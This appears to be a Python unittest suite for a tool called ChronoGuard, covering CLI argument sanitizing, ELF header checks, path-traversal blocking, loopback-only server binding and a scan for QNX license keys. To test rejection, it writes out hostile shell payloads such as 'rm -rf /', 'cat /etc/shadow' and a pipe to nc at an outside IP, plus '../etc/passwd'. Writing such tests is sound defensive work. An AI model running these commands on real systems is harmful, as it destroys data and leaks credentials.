"""
ChronoGuard — Security Audit & Secret Hygiene Test Suite.

Verifies:
  - Remote command-injection prevention in CLI argument sanitizer
  - ELF magic header validation for custom user binaries
  - Path traversal prevention in run_id validation
  - Zero exposed QNX license keys in repository source & documentation files
"""

from __future__ import annotations

import re
import tempfile
import unittest
from pathlib import Path

from chronoguard.orchestrator import _RE_SAFE_RUN_ID, sanitize_cli_args, validate_elf_binary

_RE_QNX_KEY = re.compile(r"\b[A-Z0-9]{4}-[A-Z0-9]{4}-[A-Z0-9]{4}-[A-Z0-9]{4}-[A-Z0-9]{4}\b")


class TestSecurityAndHygiene(unittest.TestCase):
    def test_sanitize_cli_args_allows_normal_flags(self) -> None:
        safe = sanitize_cli_args("--iterations 45 --warmup 10 --deadline-us 2500")
        self.assertEqual(safe, "--iterations 45 --warmup 10 --deadline-us 2500")

    def test_sanitize_cli_args_blocks_shell_injection(self) -> None:
        for payload in [
            "--iterations 10; rm -rf /",
            "--iterations $(whoami)",
            "--iterations `id`",
            "--mode baseline && cat /etc/shadow",
            "--mode baseline | nc 1.2.3.4 9999",
        ]:
            with self.assertRaises(ValueError, msg=f"Failed to reject payload: {payload}"):
                sanitize_cli_args(payload)

    def test_validate_elf_binary_rejects_non_elf_and_wrong_arch(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            fake = Path(td) / "script.sh"
            fake.write_text("#!/bin/sh\necho hi\n" + ("#" * 100), encoding="utf-8")
            with self.assertRaises(ValueError):
                validate_elf_binary(fake)

            # ELF64 LE with unsupported e_machine=3 (32-bit x86)
            wrong_arch = Path(td) / "wrong_arch"
            hdr = bytearray(64)
            hdr[0:4] = b"\x7fELF"
            hdr[4] = 2  # ELF64
            hdr[5] = 1  # little-endian
            hdr[18:20] = (3).to_bytes(2, "little")
            wrong_arch.write_bytes(bytes(hdr))
            with self.assertRaises(ValueError):
                validate_elf_binary(wrong_arch)

            # Valid ELF64 LE x86_64 (e_machine=62)
            valid = Path(td) / "good_bin"
            hdr[18:20] = (62).to_bytes(2, "little")
            valid.write_bytes(bytes(hdr))
            validate_elf_binary(valid)

    def test_serve_refuses_non_loopback_without_explicit_opt_in(self) -> None:
        from chronoguard.orchestrator import TargetConfig
        from chronoguard.server import serve_dashboard

        with self.assertRaises(ValueError):
            serve_dashboard(Path.cwd(), TargetConfig(), host="0.0.0.0", port=8080, allow_remote_bind=False)

    def test_run_id_blocks_path_traversal(self) -> None:
        self.assertIsNotNone(_RE_SAFE_RUN_ID.match("regression-mutex-pi"))
        self.assertIsNone(_RE_SAFE_RUN_ID.match("../etc/passwd"))
        self.assertIsNone(_RE_SAFE_RUN_ID.match("run;id"))
        self.assertIsNone(_RE_SAFE_RUN_ID.match("a/b"))

    def test_no_exposed_qnx_license_keys_in_repo(self) -> None:
        root = Path(__file__).resolve().parent.parent
        offenders = []
        for folder in ("docs", "chronoguard", "target", "examples", "tests"):
            base = root / folder
            if not base.exists():
                continue
            for p in base.rglob("*"):
                if not p.is_file() or p.suffix in (".o", ".bin", ".kev", ".png", ".jpg"):
                    continue
                if "build" in p.parts or "__pycache__" in p.parts:
                    continue
                text = p.read_text(encoding="utf-8", errors="ignore")
                if _RE_QNX_KEY.search(text):
                    offenders.append(str(p.relative_to(root)))
        for top in ("README.md", "pyproject.toml", "chronoguard.example.json"):
            p = root / top
            if p.exists() and _RE_QNX_KEY.search(p.read_text(encoding="utf-8", errors="ignore")):
                offenders.append(top)
        self.assertEqual(offenders, [], f"Exposed QNX license key pattern found in: {offenders}")


if __name__ == "__main__":
    unittest.main()
